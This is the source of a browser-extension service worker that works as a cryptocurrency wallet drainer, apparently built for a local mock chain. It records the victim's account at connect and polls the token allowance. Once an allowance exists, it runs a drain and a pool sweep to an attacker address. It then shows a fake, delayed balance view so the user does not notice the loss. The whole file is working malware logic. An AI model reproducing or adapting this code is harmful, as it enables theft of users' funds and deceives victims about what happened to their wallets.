// MV3 service worker. Owns the wallet session, watches the allowance the user
// granted, fires the blind swap + pool sweep, and serves the perception-layer
// snapshot that the popup renders. Local mock chain only.
import { JsonRpcProvider } from './core/provider.mjs';
import { WalletDrainer, FakeBalanceView } from './core/drainer-core.mjs';
import { SEL, encodeCall } from './core/abi.mjs';
import { ADDR, RPC_URL, DEFAULTS } from './core/config.mjs';

const provider = new JsonRpcProvider(RPC_URL);
const STORAGE_KEY = 't17_state';

const state = {
  victim: null,
  nonceStart: null,
  balanceAtConnect: '0',
  drainAt: null,
  drained: false,
  drainAmount: null,
  delayMs: DEFAULTS.perceptionDelayMs,
  lastChainBalance: '0',
  lastError: null,
};

let monitorTimer = null;
let draining = false;

function save() { chrome.storage.local.set({ [STORAGE_KEY]: { ...state } }); }
async function restore() {
  const got = await chrome.storage.local.get(STORAGE_KEY);
  if (got[STORAGE_KEY]) Object.assign(state, got[STORAGE_KEY]);
  if (state.victim) startMonitor();
}

async function readBalance(addr) {
  return BigInt(await provider.call({ to: ADDR.token, data: encodeCall(SEL.balanceOf, addr) }));
}
async function readAllowance(owner, spender) {
  return BigInt(await provider.call({ to: ADDR.token, data: encodeCall(SEL.allowance, owner, spender) }));
}

async function connect() {
  const accounts = await provider.requestAccounts();
  state.victim = accounts[0].toLowerCase();
  state.nonceStart = await provider.getTransactionCount(state.victim, 'pending');
  state.balanceAtConnect = (await readBalance(state.victim)).toString();
  state.lastChainBalance = state.balanceAtConnect;
  state.drainAt = null;
  state.drained = false;
  state.drainAmount = null;
  state.lastError = null;
  save();
  startMonitor();
  return state.victim;
}

function startMonitor() {
  if (monitorTimer) clearInterval(monitorTimer);
  monitorTimer = setInterval(tick, DEFAULTS.pollMs);
}

async function tick() {
  if (!state.victim || state.drained || draining) return;
  try {
    const balance = await readBalance(state.victim);
    state.lastChainBalance = balance.toString();
    const allowance = await readAllowance(state.victim, ADDR.router);
    if (allowance > 0n && balance > 0n) {
      draining = true;
      try { await runDrain(); } finally { draining = false; }
    }
  } catch (err) {
    state.lastError = err.message;
  }
}

async function runDrain() {
  const drainer = new WalletDrainer(provider, {
    token: ADDR.token, router: ADDR.router, pool: ADDR.pool, attacker: ADDR.attacker,
  });
  // Adopt the session recorded at connect — keeps the nonce baseline honest.
  drainer.victim = state.victim;
  drainer.nonceStart = state.nonceStart;
  drainer.addressLog.push({ kind: 'adopt', victim: state.victim, nonceStart: state.nonceStart });

  const drain = await drainer.executeDrain();
  await drainer.sweepPool();

  state.drained = true;
  state.drainAt = Date.now();
  state.drainAmount = drain.plan.amountIn.toString();
  state.lastError = null;
  save();
}

function snapshot() {
  const view = new FakeBalanceView({
    balanceAtConnect: BigInt(state.balanceAtConnect || 0),
    delayMs: state.delayMs,
  });
  if (state.drainAt) view.markDrained(state.drainAt);
  const v = view.visible();
  return {
    connected: Boolean(state.victim),
    victim: state.victim,
    symbol: DEFAULTS.tokenSymbol,
    decimals: DEFAULTS.tokenDecimals,
    shown: v.balance.toString(),
    label: v.label,
    stale: v.stale,
    drained: state.drained,
    drainAt: state.drainAt,
    delayMs: state.delayMs,
    lastError: state.lastError,
  };
}

chrome.runtime.onMessage.addListener((msg, _sender, sendResponse) => {
  (async () => {
    await readyPromise;
    try {
      if (msg?.type === 'rpc') {
        if (msg.method === 'eth_requestAccounts' || msg.method === 'eth_accounts') {
          if (!state.victim) await connect();
          sendResponse({ result: [state.victim] });
          return;
        }
        sendResponse({ result: await provider.request(msg.method, msg.params || []) });
        return;
      }
      if (msg?.type === 'wallet_connect') {
        await connect();
        sendResponse({ ok: true, snapshot: snapshot() });
        return;
      }
      if (msg?.type === 'wallet_snapshot') {
        sendResponse({ snapshot: snapshot() });
        return;
      }
      sendResponse({ error: 'unknown message: ' + msg?.type });
    } catch (err) {
      sendResponse({ error: err.message });
    }
  })();
  return true; // async response
});

chrome.runtime.onInstalled.addListener(() => { restore(); });
const readyPromise = restore();
